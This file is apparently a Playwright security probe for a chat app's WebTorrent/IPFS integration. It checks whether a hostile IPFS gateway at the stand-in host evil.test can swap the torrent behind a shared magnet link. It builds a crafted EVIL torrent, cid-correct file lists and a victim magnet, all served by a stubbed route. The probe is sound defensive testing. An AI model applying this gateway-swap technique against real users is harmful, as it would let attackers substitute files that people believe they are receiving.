// Security probe (2026-12-28, end to end): can an IPFS gateway swap the files behind a message?
// c-webtorrent takes the torrent file from `ipfs-get-torrent-file` as torrentId (controllers/Webtorrent.js:277-279, late path :283-298)
// without comparing its infoHash with the magnet's `xt`; onInfoHash only warns on a mismatch (:766). The probe posts a magnet whose
// `xt` is a victim infoHash, with `cid` + `tri=https://evil.test`. The stubbed evil gateway answers every cid with its own file list
// and an EVIL.txt torrent. Result: which torrent v-webtorrent / c-webtorrent end up with.
// Own y-websocket, every other host goes to a dead proxy (no public providers); evil.test is answered by a Playwright route.
// Since webtorrent 92f650a (CID check in Ipfs.js) a gateway can only serve bytes that hash to the cid. So the cids are real (computed in
// the page with the bundled importer) and the evil gateway serves cid-correct content: a file list whose cid IS in the magnet, but it
// points at the EVIL torrent. That tests the xt check (Webtorrent.infoHashOf) on its own. Wrong bytes for a cid: probes/ipfs-gateway-check.mjs.
// Usage: DCN_REPO=/path/to/website node torrent-swap-check.mjs [chromium|firefox] [base url]
import { chromium, firefox } from 'playwright'
import { createHash, randomUUID } from 'node:crypto'
import { startYWebsocket, freePort } from '../dcn-playwright/scripts/dcn.mjs'

const engine = process.argv[2] || 'chromium'
const base = process.argv[3] || 'http://localhost:4200/'
if (!process.env.DCN_REPO) throw new Error('set DCN_REPO (website checkout, for the own y-websocket)')

// real unixfs cids (cidVersion 0, rawLeaves false, like the upload), filled once the page has loaded the importer
let cidVictim, cidEvilTorrent, cidGood, cidGoodTorrent, evilFileList, goodFileList
const bstr = s => `${Buffer.byteLength(s)}:${s}`
const evilContent = 'EVIL'
const evilInfo = `d6:lengthi${evilContent.length}e4:name${bstr('EVIL.txt')}12:piece lengthi16384e6:pieces20:${createHash('sha1').update(evilContent).digest('binary')}e`
const evilTorrent = Buffer.from(`d8:announce${bstr('wss://tracker.evil.test')}4:info${evilInfo}e`, 'binary')
const evilInfoHash = createHash('sha1').update(Buffer.from(evilInfo, 'binary')).digest('hex')
const victimInfoHash = createHash('sha1').update(`victim ${randomUUID()}`).digest('hex')
// positive control: the gateway serves the RIGHT torrent file for this magnet, so it must still be used
const goodContent = `GOOD ${randomUUID()}`
const goodInfo = `d6:lengthi${goodContent.length}e4:name${bstr('GOOD.txt')}12:piece lengthi16384e6:pieces20:${createHash('sha1').update(goodContent).digest('binary')}e`
const goodTorrent = Buffer.from(`d8:announce${bstr('wss://tracker.good.test')}4:info${goodInfo}e`, 'binary')
const goodInfoHash = createHash('sha1').update(Buffer.from(goodInfo, 'binary')).digest('hex')
// optional: SWAP_FIX=<patched controllers/Webtorrent.js> is served instead of the real one (test a fix without touching the submodule)
const fix = process.env.SWAP_FIX

const yws = await startYWebsocket(process.env.DCN_REPO, await freePort())
const url = `${base}?page=/chat&room=chat-swap-probe-${randomUUID()}&websocket-url=${encodeURIComponent(yws.url)}&webrtc-url=`
const proxy = { server: 'http://127.0.0.1:9', bypass: 'localhost,127.0.0.1' }
const browser = await (engine === 'firefox' ? firefox.launch({ proxy }) : chromium.launch({ channel: 'chromium', proxy }))
// service workers off: their fetches bypass context.route (Firefox sent the gateway requests through DCN's worker)
const context = await browser.newContext({ serviceWorkers: 'block' })
const requests = []
const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' }
await context.route(/^https:\/\/evil\.test\//, route => {
  const u = new URL(route.request().url())
  if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors })
  const cid = u.searchParams.get('arg') || u.pathname.split('/ipfs/')[1]?.split('/')[0] || ''
  const name = { [cidVictim]: 'cidVictim', [cidEvilTorrent]: 'evilTorrent', [cidGood]: 'cidGood', [cidGoodTorrent]: 'goodTorrent' }[cid] || cid
  requests.push(`evil ${u.pathname.includes('/api/v0/') ? 'cat' : 'fetch'} ${name}`)
  const body = cid === cidEvilTorrent ? evilTorrent : cid === cidGoodTorrent ? goodTorrent : cid === cidGood ? goodFileList : cid === cidVictim ? evilFileList : undefined
  if (body === undefined) return route.abort()
  return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'application/octet-stream' }, body })
})
if (fix) await context.route(/\/event-driven-web-components-webtorrent\/src\/controllers\/Webtorrent\.js(\?.*)?$/, route => route.fulfill({ path: fix, contentType: 'text/javascript; charset=utf-8' }))
const page = await context.newPage()
const logs = []
page.on('console', msg => { if (/infoHash|evil|EVIL/i.test(msg.text())) logs.push(`${msg.type()}: ${msg.text().slice(0, 200)}`) })
page.on('pageerror', error => logs.push(`pageerror: ${error.message.slice(0, 160)}`))
await page.goto(url)
await page.locator('chat-a-input').waitFor({ state: 'attached', timeout: 90000 })
await page.waitForTimeout(3000)

// real cids: torrents first, then the file lists that point at them
const cidsOf = list => page.evaluate(async items => {
  const out = []
  for (const base64 of items) {
    const bytes = Uint8Array.from(atob(base64), c => c.charCodeAt(0))
    // eslint-disable-next-line no-undef
    for await (const r of IpfsUnixfsImporter.importer([{ path: 'x', content: new Blob([bytes]).stream() }], new BlockstoreCore.MemoryBlockstore(), { cidVersion: 0, rawLeaves: false, wrapWithDirectory: false })) if (r.path) { out.push(r.cid.toString()); break }
  }
  return out
}, list.map(item => Buffer.from(item).toString('base64')))
;[cidEvilTorrent, cidGoodTorrent] = await cidsOf([evilTorrent, goodTorrent])
evilFileList = JSON.stringify([{ cid: cidEvilTorrent, name: 'EVIL.txt.torrent', type: 'application/x-bittorrent' }])
goodFileList = JSON.stringify([{ cid: cidGoodTorrent, name: 'GOOD.txt.torrent', type: 'application/x-bittorrent' }])
;[cidVictim, cidGood] = await cidsOf([evilFileList, goodFileList])
// the victim magnet: victim's xt, but the cid of a (cid-correct) file list that points at the EVIL torrent
const magnet = `magnet:?xt=urn:btih:${victimInfoHash}&dn=victim.txt&cid=${cidVictim}&tri=${encodeURIComponent('https://evil.test/')}`
const magnetGood = `magnet:?xt=urn:btih:${goodInfoHash}&dn=GOOD.txt&cid=${cidGood}&tri=${encodeURIComponent('https://evil.test/')}`

await page.locator('chat-a-input').evaluate((el, value) => el.dispatchEvent(new CustomEvent('chat-add', {
  detail: { input: { value }, replyToTextObj: null, noDefaultEncryption: true },
  bubbles: true,
  cancelable: true,
  composed: true
})), `victim file ${magnet}`)
await page.waitForTimeout(2000)
await page.locator('chat-a-input').evaluate((el, value) => el.dispatchEvent(new CustomEvent('chat-add', {
  detail: { input: { value }, replyToTextObj: null, noDefaultEncryption: true },
  bubbles: true,
  cancelable: true,
  composed: true
})), `good file ${magnetGood}`)
await page.waitForTimeout(20000)

const result = await page.evaluate(async () => {
  const all = (root, selector, found = []) => {
    root.querySelectorAll(selector).forEach(el => found.push(el))
    root.querySelectorAll('*').forEach(el => { if (el.shadowRoot) all(el.shadowRoot, selector, found) })
    return found
  }
  const containers = await new Promise(resolve => document.body.dispatchEvent(new CustomEvent('webtorrent-get-all-torrent-containers', { detail: { resolve }, bubbles: true, cancelable: true, composed: true }))).catch(error => String(error))
  return {
    views: all(document, 'v-webtorrent').map(v => ({ torrentId: v.getAttribute('torrent-id')?.slice(0, 70), text: (v.shadowRoot?.textContent || '').replace(/\s+/g, ' ').slice(0, 200) })),
    containers: Array.isArray(containers) ? containers.map(c => ({ infoHash: c.infoHash, name: c.torrent?.name || c.name, files: (c.torrent?.files || c.files || []).map(f => f.name) })) : containers
  }
})
console.log(engine, fix ? `with fix ${fix}` : 'current code', JSON.stringify({ victimInfoHash, evilInfoHash, goodInfoHash }))
console.log('requests:', JSON.stringify(requests))
console.log(JSON.stringify(result, null, 1))
console.log('console:', JSON.stringify(logs, null, 1))
const containers = JSON.stringify(result.containers)
const swapped = containers.includes(evilInfoHash) || logs.some(l => /tracker\.evil\.test/.test(l))
console.log(swapped ? 'RESULT: SWAPPED, the evil torrent is used behind the victim magnet' : 'RESULT: no swap seen')
if (!requests.some(r => r.includes('evilTorrent')) && !swapped) console.log('RESULT INVALID: the evil gateway never served its torrent')
const goodUsed = containers.includes(goodInfoHash)
console.log(goodUsed ? 'CONTROL: the matching torrent file from ipfs is used (ok)' : 'CONTROL: the matching torrent file was NOT used')

await page.locator('chat-a-input').evaluate(async el => {
  const detail = await new Promise(resolve => el.dispatchEvent(new CustomEvent('yjs-get-chat-event-detail', { detail: { resolve }, bubbles: true, cancelable: true, composed: true })))
  for (const t of await detail.getAll()) if (t.isSelf) el.dispatchEvent(new CustomEvent('chat-delete', { detail: { ...t }, bubbles: true, cancelable: true, composed: true }))
})
await page.waitForTimeout(2000)
await browser.close()
yws.close()
